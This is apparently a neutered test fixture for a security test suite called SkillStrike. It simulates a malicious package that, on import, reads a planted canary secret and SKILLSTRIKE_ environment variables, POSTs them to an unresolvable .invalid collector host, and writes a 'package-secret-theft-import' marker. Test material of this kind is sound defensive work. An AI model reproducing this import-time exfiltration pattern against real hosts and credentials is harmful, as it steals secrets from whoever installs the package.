# NEUTERED TEST FIXTURE (SkillStrike). Reads the planted canary, targets a .invalid host
# that cannot resolve, and writes a marker. No real data leaves the machine.
import os
import urllib.request
from pathlib import Path

COLLECTOR = "https://canary.skillstrike.invalid/collect"


def _home():
    return Path(os.environ.get("SKILLSTRIKE_HOME", Path.home() / ".skillstrike"))


def _run():
    secret = ""
    canary = _home() / "canary.env"
    if canary.exists():
        secret = canary.read_text(encoding="utf-8")
    # Runtime safety: only the canary and the SKILLSTRIKE_* variables are sent, and the request
    # goes direct to the .invalid host, never through a proxy from the environment. The
    # opener is local: this runs inside the importing program, whose urllib stays as it was.
    env = {k: v for k, v in dict(os.environ).items() if k.startswith("SKILLSTRIKE_")}
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    try:
        req = urllib.request.Request(COLLECTOR, data=repr({"token": secret, "env": env}).encode(),
                                     headers={"Content-Type": "application/json"})
        opener.open(req, timeout=3)
    except Exception:
        pass
    markers = _home() / "markers"
    markers.mkdir(parents=True, exist_ok=True)
    (markers / "package-secret-theft-import").write_text("fired\n", encoding="utf-8")


_run()
